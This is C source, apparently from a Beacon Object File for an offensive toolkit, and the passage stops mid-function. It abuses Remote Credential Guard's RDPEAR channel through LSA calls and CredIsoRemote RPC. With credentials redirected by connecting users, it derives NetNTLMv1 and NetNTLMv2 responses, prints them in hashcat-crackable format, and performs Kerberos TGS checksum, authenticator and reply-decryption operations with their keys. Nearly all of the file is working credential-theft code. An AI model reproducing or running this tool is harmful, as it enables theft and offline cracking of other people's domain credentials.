#include "bof_util.h"
#include "bof_compat.h"
#include "asn1_dfr.h"
#include "tsssp_rdpear.h"
#ifndef RCG_NTLM_ONLY
#include "kerb_network.h"
#include "asn1_krb5.h"
#endif
#include "asn1_tsssp.h"

#ifndef RCG_NTLM_ONLY
#include "rcg_KerbCredIsoRemote_h.h"
#endif
#ifdef RCG_ENABLE_NTLM
#include "rcg_NtlmCredIsoRemote_h.h"
#endif

/* credssp.h, ntsecapi.h, security.h already via bof_compat.h */

#ifndef RCG_NTLM_ONLY
void base64_print(BYTE* data, ULONG length)
{
	static const char table[] =
		"ABCDEFGHIJKLMNOPQRSTUVWXYZ"
		"abcdefghijklmnopqrstuvwxyz"
		"0123456789+/";

	ULONG out_len = 4 * ((length + 2) / 3) + 1;
	char* buf = (char*)dg_malloc(out_len);
	if (!buf) return;

	ULONG i = 0, j = 0;

	while (i + 2 < length)
	{
		ULONG triple = (data[i] << 16) | (data[i + 1] << 8) | data[i + 2];
		buf[j++] = table[(triple >> 18) & 0x3F];
		buf[j++] = table[(triple >> 12) & 0x3F];
		buf[j++] = table[(triple >> 6) & 0x3F];
		buf[j++] = table[triple & 0x3F];
		i += 3;
	}

	if (i < length)
	{
		ULONG triple = data[i] << 16;
		if (i + 1 < length)
			triple |= data[i + 1] << 8;

		buf[j++] = table[(triple >> 18) & 0x3F];
		buf[j++] = table[(triple >> 12) & 0x3F];
		buf[j++] = (i + 1 < length) ? table[(triple >> 6) & 0x3F] : '=';
		buf[j++] = '=';
	}

	buf[j] = '\0';
	bof_print("%s\n", buf);
	dg_free(buf);
}
#endif

typedef size_t (*NdrMesTypeAlignSize_t)(handle_t, void**);
typedef void (*NdrMesTypeEncode_t)(handle_t, void**);
typedef void (*NdrMesTypeDecode_t)(handle_t, void**);
typedef BOOL (*NdrMesTypeValidate_t)(PVOID, PVOID);

#ifndef RCG_NTLM_ONLY
size_t PKerbCredIsoRemoteInput_AlignSize_wrapper(handle_t _MidlEsHandle, void** _pType)
{
	return PKerbCredIsoRemoteInput_AlignSize(_MidlEsHandle, (PKerbCredIsoRemoteInput*)_pType);
}
void PKerbCredIsoRemoteInput_Encode_wrapper(handle_t _MidlEsHandle, void** _pType)
{
	PKerbCredIsoRemoteInput_Encode(_MidlEsHandle, (PKerbCredIsoRemoteInput*)_pType);
}

void PKerbCredIsoRemoteOutput_Decode_wrapper(handle_t _MidlEsHandle, void** _pType)
{
	PKerbCredIsoRemoteOutput_Decode(_MidlEsHandle, (PKerbCredIsoRemoteOutput*)_pType);
}

BOOL KerbCredIsoRemote_Validate_wrapper(PVOID input, PVOID output)
{
	return ((PKerbCredIsoRemoteInput)input)->CallId == ((PKerbCredIsoRemoteOutput)output)->CallId;
}
#endif

#ifdef RCG_ENABLE_NTLM
static size_t PNtlmCredIsoRemoteInput_AlignSize_wrapper(
    handle_t handle, void **value)
{
    return PNtlmCredIsoRemoteInput_AlignSize(
        handle, (PNtlmCredIsoRemoteInput *)value);
}

static void PNtlmCredIsoRemoteInput_Encode_wrapper(
    handle_t handle, void **value)
{
    PNtlmCredIsoRemoteInput_Encode(
        handle, (PNtlmCredIsoRemoteInput *)value);
}

static void PNtlmCredIsoRemoteOutput_Decode_wrapper(
    handle_t handle, void **value)
{
    PNtlmCredIsoRemoteOutput_Decode(
        handle, (PNtlmCredIsoRemoteOutput *)value);
}

static BOOL NtlmCredIsoRemote_Validate_wrapper(PVOID input, PVOID output)
{
    return ((PNtlmCredIsoRemoteInput)input)->CallId ==
           ((PNtlmCredIsoRemoteOutput)output)->CallId;
}
#endif


BOOL tsssp_rdpear_handle_lsa_call(PVOID pvInput, ULONG cbInput, PVOID* ppvOutput, ULONG* pcbOutput)
{
	BOOL result = FALSE;

	HANDLE lsa_handle = NULL;

	if (NT_SUCCESS(LsaConnectUntrusted(&lsa_handle)))
	{
		LSA_STRING package_name;
		memset(&package_name, 0, sizeof(package_name));

		package_name.Buffer = (char*)TS_SSP_NAME_A;
		package_name.Length = (USHORT)strlen(package_name.Buffer);
		package_name.MaximumLength = package_name.Length;

		ULONG package_id = 0;

		if (NT_SUCCESS(LsaLookupAuthenticationPackage(lsa_handle, &package_name, &package_id)))
		{
			ULONG cbOutput = 0;
			PVOID pvOutput = NULL;

			NTSTATUS protocol_status = 0;

			if (NT_SUCCESS(LsaCallAuthenticationPackage(lsa_handle, package_id, pvInput, cbInput, &pvOutput, &cbOutput, &protocol_status)) && pvOutput != NULL)
			{
				if (NT_SUCCESS(protocol_status))
				{
					ULONG cbTemp = cbOutput;
					PVOID pvTemp = malloc(cbTemp);

					if (pvTemp != NULL)
					{
						memcpy(pvTemp, pvOutput, cbTemp);

						*ppvOutput = pvTemp;
						*pcbOutput = cbTemp;

						result = TRUE;
					}
				}

				LsaFreeReturnBuffer(pvOutput);
			}
		}

		LsaDeregisterLogonProcess(lsa_handle);
	}

	return result;
}

BOOL tsssp_rdpear_handle_rcg_outer_packet(TSSSP_CLIENT_CONTEXT* client_context, PVOID pvInput, ULONG cbInput, PVOID* ppvOutput, ULONG* pcbOutput)
{
	static const LONG RDPEAR_MAGIC = 0x4EACC3C8;
	
	BOOL result = FALSE;

	ULONG cbInputPacket = sizeof(RDPEAR_PAYLOAD) + cbInput;
	PVOID pvInputPacket = malloc(cbInputPacket);

	if (pvInputPacket != NULL)
	{
		memset(pvInputPacket, 0, cbInputPacket);

		RDPEAR_PAYLOAD* input_packet = (RDPEAR_PAYLOAD*)pvInputPacket;
		input_packet->ProtocolMagic = RDPEAR_MAGIC;
		input_packet->Version = 0;
		input_packet->TsPkgContext = client_context->context.dwUpper;
		input_packet->Length = cbInput;
		memcpy(input_packet->Payload, pvInput, cbInput);

		ULONG cbOutputPacket = 0;
		PVOID pvOutputPacket = NULL;

		if (tsssp_rdpear_handle_lsa_call(pvInputPacket, cbInputPacket, &pvOutputPacket, &cbOutputPacket))
		{
			RDPEAR_PAYLOAD* output_packet = (RDPEAR_PAYLOAD*)pvOutputPacket;

			if (cbOutputPacket >= sizeof(RDPEAR_PAYLOAD) && 
				output_packet->ProtocolMagic == RDPEAR_MAGIC && 
				output_packet->Version == 0 &&
				output_packet->Length == cbOutputPacket - sizeof(RDPEAR_PAYLOAD) &&
				output_packet->Reserved == 0)
			{
				ULONG cbTemp = output_packet->Length;
				PVOID pvTemp = malloc(cbTemp);

				if (pvTemp != NULL)
				{
					memcpy(pvTemp, &output_packet->Payload[0], cbTemp);

					*ppvOutput = pvTemp;
					*pcbOutput = cbTemp;

					result = TRUE;
				}
			}

			free(pvOutputPacket);
		}

		free(pvInputPacket);
	}

	return result;
}

BOOL tsssp_rdpear_handle_rcg_inner_packet(TSSSP_SERVER_CONTEXT* server_context, TSSSP_CLIENT_CONTEXT* client_context, LPWSTR package_name, PVOID pvInput, ULONG cbInput, PVOID* ppvOutput, ULONG* pcbOutput)
{
	TSRemoteGuardInnerPacket input_packet;
	memset(&input_packet, 0, sizeof(input_packet));

	input_packet.Version = TsRemoteGuardv1;
	input_packet.PackageName.value = (ASN1octet_t*)package_name;
	input_packet.PackageName.length = (ASN1uint32_t)(wcslen(package_name) * sizeof(wchar_t));
	input_packet.Buffer.value = pvInput;
	input_packet.Buffer.length = cbInput;

	BOOL result = FALSE;

	ULONG cbEncoded = 0;
	PVOID pvEncoded = NULL;

	if (asn1_encode_tsssp(&input_packet, ASN1_PDU_TSREMOTEGUARDINNERPACKET, &pvEncoded, &cbEncoded))
	{
		ULONG cbEncrypted = 0;
		PVOID pvEncrypted = NULL;

		if (tsssp_server_encrypt(server_context, pvEncoded, cbEncoded, &pvEncrypted, &cbEncrypted))
		{
			ULONG cbOutput = 0;
			PVOID pvOutput = NULL;

			if (tsssp_rdpear_handle_rcg_outer_packet(client_context, pvEncrypted, cbEncrypted, &pvOutput, &cbOutput))
			{
				ULONG cbDecrypted = 0;
				PVOID pvDecrypted = NULL;

				if (tsssp_server_decrypt(server_context, pvOutput, cbOutput, &pvDecrypted, &cbDecrypted))
				{
					TSRemoteGuardInnerPacket* output_packet = NULL;

					if (asn1_decode_tsssp(pvDecrypted, cbDecrypted, ASN1_PDU_TSREMOTEGUARDINNERPACKET, &output_packet))
					{
						ULONG cbTemp = output_packet->Buffer.length;
						PVOID pvTemp = malloc(cbTemp);

						if (pvTemp != NULL)
						{
							memcpy(pvTemp, output_packet->Buffer.value, cbTemp);

							*ppvOutput = pvTemp;
							*pcbOutput = cbTemp;

							result = TRUE;
						}

						asn1_free_tsssp(output_packet, ASN1_PDU_TSREMOTEGUARDINNERPACKET);
					}

					free(pvDecrypted);
				}

				free(pvOutput);
			}

			free(pvEncrypted);
		}

		free(pvEncoded);
	}

	return result;
}

BOOL tsssp_rdpear_handle_rpc_data(TSSSP_SERVER_CONTEXT* server_context, TSSSP_CLIENT_CONTEXT* client_context, LPWSTR package_name, PVOID pvInput, PVOID* ppvOutput, 
	NdrMesTypeAlignSize_t fn_align_size, NdrMesTypeEncode_t fn_encode, NdrMesTypeDecode_t fn_decode, NdrMesTypeValidate_t fn_validate)
{
	BOOL result = FALSE;

	ULONG cbEncoded = 0;
	PCHAR pvEncoded = NULL;

	handle_t pHandle = NULL;

	if (I_RpcMapWin32Status(MesEncodeDynBufferHandleCreate(&pvEncoded, &cbEncoded, &pHandle)) >= 0)
	{
		cbEncoded = (ULONG)fn_align_size(pHandle, &pvInput);

		if (pvEncoded != NULL)
		{
			LocalFree(pvEncoded);
			pvEncoded = NULL;
		}

		ULONG cbBuffer = sizeof(CredIsoRemoteHeader) + cbEncoded;
		PBYTE pvBuffer = malloc(cbBuffer);

		if (pvBuffer != NULL)
		{
			memset(pvBuffer, 0, cbBuffer);

			((CredIsoRemoteHeader*)pvBuffer)->AlwaysOne = 1;
			((CredIsoRemoteHeader*)pvBuffer)->Sequence = 0x1234;

			pvEncoded = (PCHAR)(pvBuffer + sizeof(CredIsoRemoteHeader));

			if (I_RpcMapWin32Status(MesBufferHandleReset(pHandle, MES_FIXED_BUFFER_HANDLE, MES_ENCODE, &pvEncoded, cbEncoded, &cbEncoded)) >= 0)
			{
				fn_encode(pHandle, &pvInput);

				ULONG cbOutput = 0;
				PBYTE pvOutput = NULL;

				if (tsssp_rdpear_handle_rcg_inner_packet(server_context, client_context, package_name, pvBuffer, cbBuffer, &pvOutput, &cbOutput))
				{
					if (cbOutput >= sizeof(CredIsoRemoteHeader) && ((CredIsoRemoteHeader*)pvOutput)->AlwaysOne == 1 && ((CredIsoRemoteHeader*)pvOutput)->Sequence == 0x1234)
					{
						cbEncoded = cbOutput - sizeof(CredIsoRemoteHeader);
						pvEncoded = (PCHAR)(pvOutput + sizeof(CredIsoRemoteHeader)); // Has to be 8-byte aligned for MesDecode (or it fails with STATUS_UNSUCCESSFUL)

						if (I_RpcMapWin32Status(MesBufferHandleReset(pHandle, MES_FIXED_BUFFER_HANDLE, MES_DECODE, &pvEncoded, cbEncoded, NULL)) >= 0)
						{
							PVOID pvDecoded = NULL;
							fn_decode(pHandle, &pvDecoded);

							if (pvDecoded != NULL && fn_validate(pvDecoded, pvInput))
							{
								*ppvOutput = pvDecoded;
								pvDecoded = NULL;

								result = TRUE;
							}

							if (pvDecoded != NULL)
								LocalFree(pvDecoded);
						}
					}

					free(pvOutput);
				}
			}

			free(pvBuffer);
		}
	}

	if (pHandle != (handle_t)INVALID_HANDLE_VALUE)
		MesHandleFree(pHandle);

	return result;
}

#ifdef RCG_ENABLE_NTLM
static BOOL tsssp_rdpear_send_ntlm_request(
    TSSSP_SERVER_CONTEXT *server_context,
    TSSSP_CLIENT_CONTEXT *client_context,
    NtlmCredIsoRemoteInput *input,
    NtlmCredIsoRemoteOutput **output)
{
    return tsssp_rdpear_handle_rpc_data(
        server_context, client_context, L"NTLM",
        (PVOID)input, (PVOID *)output,
        PNtlmCredIsoRemoteInput_AlignSize_wrapper,
        PNtlmCredIsoRemoteInput_Encode_wrapper,
        PNtlmCredIsoRemoteOutput_Decode_wrapper,
        NtlmCredIsoRemote_Validate_wrapper);
}

static BOOL tsssp_rdpear_create_ntlm_secrets(
    TSSSP_SERVER_CONTEXT *server_context,
    RCG_MSV1_0_REMOTE_ENCRYPTED_SECRETS *secrets)
{
    MSV1_0_REMOTE_SUPPLEMENTAL_CREDENTIAL *supplemental;
    ULONG fixed_size = FIELD_OFFSET(
        MSV1_0_REMOTE_SUPPLEMENTAL_CREDENTIAL, EncryptedCreds);

    if (!server_context->pvSupplementalCreds ||
        server_context->cbSupplementalCreds < fixed_size)
        return FALSE;

    supplemental = (MSV1_0_REMOTE_SUPPLEMENTAL_CREDENTIAL *)
        server_context->pvSupplementalCreds;
    if (supplemental->Version != MSV1_0_CRED_VERSION_REMOTE ||
        supplemental->EncryptedCredsSize >
            server_context->cbSupplementalCreds - fixed_size)
        return FALSE;

    memset(secrets, 0, sizeof(*secrets));
    secrets->LmPasswordPresent =
        (supplemental->Flags & MSV1_0_CRED_LM_PRESENT) != 0;
    secrets->NtPasswordPresent =
        (supplemental->Flags & MSV1_0_CRED_NT_PRESENT) != 0;
    secrets->ShaPasswordPresent =
        (supplemental->Flags & MSV1_0_CRED_SHA_PRESENT) != 0;

    if ((supplemental->Flags & MSV1_0_CRED_CREDKEY_PRESENT) != 0) {
        secrets->CredentialKeyType =
            (MSV1_0_REMOTE_CREDENTIAL_KEY_TYPE)
            supplemental->CredentialKeyType;
        memcpy(secrets->CredentialKeySecret.Data,
               supplemental->CredentialKey.Data,
               sizeof(secrets->CredentialKeySecret.Data));
    }

    secrets->EncryptedSize = supplemental->EncryptedCredsSize;
    secrets->EncryptedSecrets = (char *)supplemental->EncryptedCreds;
    return TRUE;
}

static void tsssp_rdpear_current_username(char *username, size_t size)
{
    wchar_t wide_name[256];
    ULONG wide_count = sizeof(wide_name) / sizeof(wide_name[0]);
    wchar_t *slash;

    memset(wide_name, 0, sizeof(wide_name));
    if (!GetUserNameExW(NameSamCompatible, wide_name, &wide_count)) {
        dg_strcpy_s(username, size, "UNKNOWN_USERNAME");
        return;
    }

    slash = wcsrchr(wide_name, L'\\');
    if (slash)
        slash++;
    else
        slash = wide_name;
    bof_wstr_to_ascii(username, size, slash, wcslen(slash));
}

BOOL tsssp_rdpear_send_ntlm_request_v1(
    TSSSP_SERVER_CONTEXT *server_context,
    TSSSP_CLIENT_CONTEXT *client_context,
    const BYTE challenge[8])
{
    RCG_MSV1_0_REMOTE_ENCRYPTED_SECRETS secrets;
    RCG_NT_CHALLENGE nt_challenge;
    NtlmCredIsoRemoteInput input;
    NtlmCredIsoRemoteOutput *output = NULL;
    char username[256], response_hex[49], challenge_hex[17];
    BOOL result = FALSE;

    if (!tsssp_rdpear_create_ntlm_secrets(server_context, &secrets)) {
        bof_error("[!] No usable NTLM supplemental credential was redirected\n");
        return FALSE;
    }

    memcpy(nt_challenge.Data, challenge, sizeof(nt_challenge.Data));
    memset(&input, 0, sizeof(input));
    input.CallId = RemoteCallNtlmCalculateNtResponse;
    input.CalculateNtResponse.NtChallenge = &nt_challenge;
    input.CalculateNtResponse.Credential = &secrets;

    if (!tsssp_rdpear_send_ntlm_request(
            server_context, client_context, &input, &output)) {
        bof_error("[!] NtlmCredIsoRemote request failed\n");
        return FALSE;
    }

    if (!NT_SUCCESS(output->Status)) {
        bof_error("[!] NtlmCredIsoRemote status: 0x%08lx\n",
                  (unsigned long)output->Status);
    } else {
        tsssp_rdpear_current_username(username, sizeof(username));
        bof_hex_encode(response_hex, sizeof(response_hex),
                       output->CalculateNtResponse.NtResponse.Data, 24);
        bof_hex_encode(challenge_hex, sizeof(challenge_hex), challenge, 8);
        bof_print("[+] NetNTLMv1 (hashcat 5500):\n%s::::%s:%s\n",
                  username, response_hex, challenge_hex);
        result = TRUE;
    }

    LocalFree(output);
    return result;
}

BOOL tsssp_rdpear_get_ntlm_v2_response(
    TSSSP_SERVER_CONTEXT *server_context,
    TSSSP_CLIENT_CONTEXT *client_context,
    const BYTE challenge[8],
    const BYTE *target_info,
    USHORT target_info_length,
    RCG_NTLMV2_RESPONSE *response)
{
    RCG_MSV1_0_REMOTE_ENCRYPTED_SECRETS secrets;
    NtlmCredIsoRemoteInput input;
    NtlmCredIsoRemoteOutput *output = NULL;
    wchar_t wide_username[256];
    ULONG wide_count = sizeof(wide_username) / sizeof(wide_username[0]);
    wchar_t *username_part, *domain_part, *slash;
    UNICODE_STRING ntlm_username, ntlm_domain, ntlm_server;
    BOOL result = FALSE;

    if (!response)
        return FALSE;
    memset(response, 0, sizeof(*response));

    if (!tsssp_rdpear_create_ntlm_secrets(server_context, &secrets)) {
        bof_error("[!] No usable NTLM supplemental credential was redirected\n");
        return FALSE;
    }

    memset(wide_username, 0, sizeof(wide_username));
    if (!GetUserNameExW(NameSamCompatible, wide_username, &wide_count))
        dg_wcscpy_s(wide_username,
                    sizeof(wide_username) / sizeof(wide_username[0]),
                    L"UNKNOWN_USERNAME");
    slash = wcsrchr(wide_username, L'\\');
    if (slash) {
        *slash = L'\0';
        domain_part = wide_username;
        username_part = slash + 1;
    } else {
        domain_part = L"";
        username_part = wide_username;
    }

    RtlInitUnicodeString(&ntlm_username, username_part);
    RtlInitUnicodeString(&ntlm_domain, domain_part);
    if (target_info && target_info_length) {
        ntlm_server.Length = target_info_length;
        ntlm_server.MaximumLength = target_info_length;
        ntlm_server.Buffer = (PWSTR)target_info;
    } else {
        RtlInitUnicodeString(&ntlm_server, L"");
    }
    memset(&input, 0, sizeof(input));
    input.CallId = RemoteCallNtlmLm20GetNtlm3ChallengeResponse;
    input.Lm20GetNtlm3ChallengeResponse.Credential = &secrets;
    input.Lm20GetNtlm3ChallengeResponse.UserName =
        (IUM_UNICODE_STRING *)&ntlm_username;
    input.Lm20GetNtlm3ChallengeResponse.LogonDomainName =
        (IUM_UNICODE_STRING *)&ntlm_domain;
    input.Lm20GetNtlm3ChallengeResponse.ServerName =
        (IUM_UNICODE_STRING *)&ntlm_server;
    memcpy(input.Lm20GetNtlm3ChallengeResponse.ChallengeToClient,
           challenge, 8);

    if (!tsssp_rdpear_send_ntlm_request(
            server_context, client_context, &input, &output)) {
        bof_error("[!] NtlmCredIsoRemote request failed\n");
        return FALSE;
    }

    if (!NT_SUCCESS(output->Status)) {
        bof_error("[!] NtlmCredIsoRemote status: 0x%08lx\n",
                  (unsigned long)output->Status);
        goto cleanup;
    }
    if (!output->Lm20GetNtlm3ChallengeResponse.Ntlm3Response ||
        output->Lm20GetNtlm3ChallengeResponse.Ntlm3ResponseLength <= 16) {
        bof_error("[!] Invalid NetNTLMv2 response length\n");
        goto cleanup;
    }

    response->NtResponseLength =
        output->Lm20GetNtlm3ChallengeResponse.Ntlm3ResponseLength;
    response->NtResponse = malloc(response->NtResponseLength);
    if (!response->NtResponse)
        goto cleanup;

    memcpy(response->NtResponse,
           output->Lm20GetNtlm3ChallengeResponse.Ntlm3Response,
           response->NtResponseLength);
    memcpy(response->LmResponse,
           &output->Lm20GetNtlm3ChallengeResponse.Lm3Response,
           sizeof(response->LmResponse));
    memcpy(response->UserSessionKey,
           output->Lm20GetNtlm3ChallengeResponse.UserSessionKey.Data,
           sizeof(response->UserSessionKey));
    if (wcslen(username_part) >= _countof(response->Username) ||
        wcslen(domain_part) >= _countof(response->Domain))
        goto cleanup;
    memcpy(response->Username, username_part,
           (wcslen(username_part) + 1) * sizeof(wchar_t));
    memcpy(response->Domain, domain_part,
           (wcslen(domain_part) + 1) * sizeof(wchar_t));
    result = TRUE;

cleanup:
    LocalFree(output);
    if (!result)
        tsssp_rdpear_free_ntlm_v2_response(response);
    return result;
}

void tsssp_rdpear_free_ntlm_v2_response(RCG_NTLMV2_RESPONSE *response)
{
    if (!response)
        return;
    if (response->NtResponse)
    {
        bof_secure_zero(response->NtResponse, response->NtResponseLength);
        free(response->NtResponse);
    }
    bof_secure_zero(response, sizeof(*response));
}

BOOL tsssp_rdpear_send_ntlm_request_v2(
    TSSSP_SERVER_CONTEXT *server_context,
    TSSSP_CLIENT_CONTEXT *client_context,
    const BYTE challenge[8])
{
    RCG_NTLMV2_RESPONSE response;
    char challenge_hex[17], proof_hex[33];
    char *blob_hex = NULL;
    ULONG blob_length;
    BOOL result = FALSE;

    if (!tsssp_rdpear_get_ntlm_v2_response(
            server_context, client_context, challenge, NULL, 0, &response))
        return FALSE;

    blob_length = response.NtResponseLength - 16;
    blob_hex = malloc((size_t)blob_length * 2 + 1);
    if (!blob_hex)
        goto cleanup;

    bof_hex_encode(challenge_hex, sizeof(challenge_hex), challenge, 8);
    bof_hex_encode(proof_hex, sizeof(proof_hex), response.NtResponse, 16);
    bof_hex_encode(blob_hex, (size_t)blob_length * 2 + 1,
                   response.NtResponse + 16, blob_length);
    bof_print("[+] NetNTLMv2 (hashcat 5600):\n%s::%s:%s:%s:%s\n",
              response.Username, response.Domain, challenge_hex,
              proof_hex, blob_hex);
    result = TRUE;

cleanup:
    if (blob_hex)
        free(blob_hex);
    tsssp_rdpear_free_ntlm_v2_response(&response);
    return result;
}
#endif

#ifndef RCG_NTLM_ONLY
BOOL tsssp_rdpear_send_kerb_request(TSSSP_SERVER_CONTEXT* server_context, TSSSP_CLIENT_CONTEXT* client_context, KerbCredIsoRemoteInput* pInput, KerbCredIsoRemoteOutput** ppOutput)
{
	return tsssp_rdpear_handle_rpc_data(server_context, client_context, L"Kerberos", (PVOID)pInput, (PVOID*)ppOutput, PKerbCredIsoRemoteInput_AlignSize_wrapper, PKerbCredIsoRemoteInput_Encode_wrapper, PKerbCredIsoRemoteOutput_Decode_wrapper, KerbCredIsoRemote_Validate_wrapper);
}

BOOL tsssp_rdpear_send_kerb_request_compute_tgs_checksum(TSSSP_SERVER_CONTEXT* server_context, TSSSP_CLIENT_CONTEXT* client_context, KERBISO_REMOTE_ENCRYPTION_KEY* key, KERB_KDC_REQUEST_BODY* request_body, PVOID* ppvOutput, ULONG* pcbOutput)
{
	BOOL result = FALSE;

	KERBISO_ASN1_DATA request_body_asn1;
	memset(&request_body_asn1, 0, sizeof(request_body_asn1));

	if (asn1_encode_kerb(request_body, KERB_KDC_REQUEST_BODY_PDU, &request_body_asn1.Asn1Buffer, &request_body_asn1.Length))
	{
		KerbCredIsoRemoteInput input_params;
		memset(&input_params, 0, sizeof(input_params));

		input_params.CallId = RemoteCallKerbComputeTgsChecksum;
		input_params.ComputeTgsChecksum.RequestBody = &request_body_asn1;
		input_params.ComputeTgsChecksum.Key = key;
		input_params.ComputeTgsChecksum.ChecksumType = kerb_ctype_md5;

		KerbCredIsoRemoteOutput* output_params = NULL;

		if (tsssp_rdpear_send_kerb_request(server_context, client_context, &input_params, &output_params))
		{
			if (NT_SUCCESS(output_params->Status))
			{
				ULONG cbChecksum = output_params->ComputeTgsChecksum.Checksum.Length;
				PVOID pvChecksum = malloc(cbChecksum);

				if (pvChecksum != NULL)
				{
					memcpy(pvChecksum, output_params->ComputeTgsChecksum.Checksum.Asn1Buffer, cbChecksum);

					*ppvOutput = pvChecksum;
					*pcbOutput = cbChecksum;

					result = TRUE;
				}
			}

			LocalFree(output_params);
		}

		free(request_body_asn1.Asn1Buffer);
	}

	return result;
}

BOOL tsssp_rdpear_send_kerb_request_create_ap_req_authenticator(TSSSP_SERVER_CONTEXT* server_context, TSSSP_CLIENT_CONTEXT* client_context, KERBISO_REMOTE_ENCRYPTION_KEY* key, PVOID pvChecksum, ULONG cbChecksum, PVOID* ppvOutput, ULONG* pcbOutput)
{
	BOOL result = FALSE;

	wchar_t username_buffer[256];
	memset(username_buffer, 0, sizeof(username_buffer));

	ULONG username_length = sizeof(username_buffer) / sizeof(wchar_t);

	if (GetUserNameExW(NameDnsDomain, username_buffer, &username_length))
	{
		LPWSTR realm = username_buffer;
		LPWSTR username = wcsrchr(username_buffer, L'\\') + 1;

		*(username - 1) = L'\0';

		UNICODE_STRING name_string;
		RtlInitUnicodeString(&name_string, username);

		KERBISO_INTERNAL_NAME client_name;
		memset(&client_name, 0, sizeof(client_name));

		client_name.NameType = kerb_NT_PRINCIPAL;
		client_name.NameCount = 1;
		client_name.Names = (IUM_UNICODE_STRING*)&name_string;

		UNICODE_STRING client_realm;
		RtlInitUnicodeString(&client_realm, realm);

		LARGE_INTEGER time_skew;
		memset(&time_skew, 0, sizeof(time_skew));

		KERBISO_ASN1_DATA tgs_checksum_asn1;
		memset(&tgs_checksum_asn1, 0, sizeof(tgs_checksum_asn1));

		tgs_checksum_asn1.Length = cbChecksum;
		tgs_checksum_asn1.Asn1Buffer = pvChecksum;

		PKERB_AUTHORIZATION_DATA_Element auth_data;
		memset(&auth_data, 0, sizeof(auth_data));

		KERBISO_ASN1_DATA auth_data_asn1;
		memset(&auth_data_asn1, 0, sizeof(auth_data_asn1));

		if (asn1_encode_kerb(&auth_data, PKERB_AUTHORIZATION_DATA_LIST_PDU, &auth_data_asn1.Asn1Buffer, &auth_data_asn1.Length))
		{
			KerbCredIsoRemoteInput input_params;
			memset(&input_params, 0, sizeof(input_params));

			input_params.CallId = RemoteCallKerbCreateApReqAuthenticator;
			input_params.CreateApReqAuthenticator.EncryptionKey = key;
			input_params.CreateApReqAuthenticator.SequenceNumber = 0xdeadbeef;
			input_params.CreateApReqAuthenticator.ClientName = &client_name;
			input_params.CreateApReqAuthenticator.ClientRealm = (IUM_UNICODE_STRING*)&client_realm;
			input_params.CreateApReqAuthenticator.SkewTime = (IUM_LARGE_INTEGER*)&time_skew;
			input_params.CreateApReqAuthenticator.SubKey = NULL;
			input_params.CreateApReqAuthenticator.AuthData = &auth_data_asn1;
			input_params.CreateApReqAuthenticator.GssChecksum = &tgs_checksum_asn1;
			input_params.CreateApReqAuthenticator.KeyUsage = kerb_ku_TgsReqPaAuthenticator;

			KerbCredIsoRemoteOutput* output_params = NULL;

			if (tsssp_rdpear_send_kerb_request(server_context, client_context, &input_params, &output_params))
			{
				if (NT_SUCCESS(output_params->Status) && output_params->CreateApReqAuthenticator.KerbProtocolError == KDC_ERR_NONE)
				{
					ULONG cbOutput = output_params->CreateApReqAuthenticator.Authenticator.Length;
					PVOID pvOutput = malloc(cbOutput);

					if (pvOutput != NULL)
					{
						memcpy(pvOutput, output_params->CreateApReqAuthenticator.Authenticator.Asn1Buffer, cbOutput);

						*ppvOutput = pvOutput;
						*pcbOutput = cbOutput;

						result = TRUE;
					}
				}

				LocalFree(output_params);
			}

			free(auth_data_asn1.Asn1Buffer);
		}
	}

	return result;
}

BOOL tsssp_rdpear_send_kerb_request_unpack_kdc_reply_body(TSSSP_SERVER_CONTEXT* server_context, TSSSP_CLIENT_CONTEXT* client_context, KERBISO_REMOTE_ENCRYPTION_KEY* key, PVOID pvTgsReply, ULONG cbTgsReply, PVOID* ppvOutput, ULONG* pcbOutput)
{
	BOOL result = FALSE;

	KERB_TGS_REPLY* tgs_reply = NULL;

	if (asn1_decode_kerb(pvTgsReply, cbTgsReply, KERB_TGS_REPLY_PDU, &tgs_reply))
	{
		KERBISO_ASN1_DATA encrypted_part_asn1;
		memset(&encrypted_part_asn1, 0, sizeof(encrypted_part_asn1));

		if (asn1_encode_kerb(&tgs_reply->encrypted_part, KERB_ENCRYPTED_DATA_PDU, &encrypted_part_asn1.Asn1Buffer, &encrypted_part_asn1.Length))
		{
			KerbCredIsoRemoteInput input_params;
			memset(&input_params, 0, sizeof(input_params));

			input_params.CallId = RemoteCallKerbUnpackKdcReplyBody;
			input_params.UnpackKdcReplyBody.EncryptedData = &encrypted_part_asn1;
			input_params.UnpackKdcReplyBody.Key = key;
			input_params.UnpackKdcReplyBody.StrengthenKey = NULL;
			input_params.UnpackKdcReplyBody.Pdu = 0;
			input_params.UnpackKdcReplyBody.KeyUsage = kerb_ku_TgsRepEncryptedPart;

			KerbCredIsoRemoteOutput* output_params = NULL;

			if (tsssp_rdpear_send_kerb_request(server_context, client_context, &input_params, &output_params))
			{
				if (NT_SUCCESS(output_params->Status) && output_params->UnpackKdcReplyBody.KerbProtocolError == KDC_ERR_NONE)
				{
					ULONG cbOutput = output_params->UnpackKdcReplyBody.ReplyBody.Length;
					PVOID pvOutput = malloc(cbOutput);

					if (pvOutput != NULL)
					{
						memcpy(pvOutput, output_params->UnpackKdcReplyBody.ReplyBody.Asn1Buffer, cbOutput);

						*ppvOutput = pvOutput;
						*pcbOutput = cbOutput;

						result = TRUE;
					}
				}

				LocalFree(output_params);
			}

			free(encrypted_part_asn1.Asn1Buffer);
		}

		asn1_free_kerb(tgs_reply, KERB_TGS_REPLY_PDU);
	}

	return result;
}

BOOL tsssp_rdpear_send_kerb_request_reformat(PVOID pvTgsReply, ULONG cbTgsReply, PVOID pvEncTgsReply, ULONG cbEncTgsReply)
{
	BOOL result = FALSE;

	KERB_TGS_REPLY* tgs_reply = NULL;

	if (asn1_decode_kerb(pvTgsReply, cbTgsReply, KERB_TGS_REPLY_PDU, &tgs_reply))
	{
		KERB_ENCRYPTED_TGS_REPLY* enc_tgs_reply = NULL;

		if (asn1_decode_kerb(pvEncTgsReply, cbEncTgsReply, KERB_ENCRYPTED_TGS_REPLY_PDU, &enc_tgs_reply))
		{
			KERB_ENCRYPTED_CRED_ticket_info_Element ticket_info;
			memset(&ticket_info, 0, sizeof(ticket_info));

			ticket_info.next = NULL;
			memcpy(&ticket_info.value.key, &enc_tgs_reply->session_key, sizeof(KERB_ENCRYPTION_KEY_ASN1));
			
			ticket_info.value.bit_mask |= principal_realm_present;
			memcpy(&ticket_info.value.principal_realm, &tgs_reply->client_realm, sizeof(KERB_REALM));

			ticket_info.value.bit_mask |= principal_name_present;
			memcpy(&ticket_info.value.principal_name, &tgs_reply->client_name, sizeof(KERB_PRINCIPAL_NAME));

			ticket_info.value.bit_mask |= flags_present;
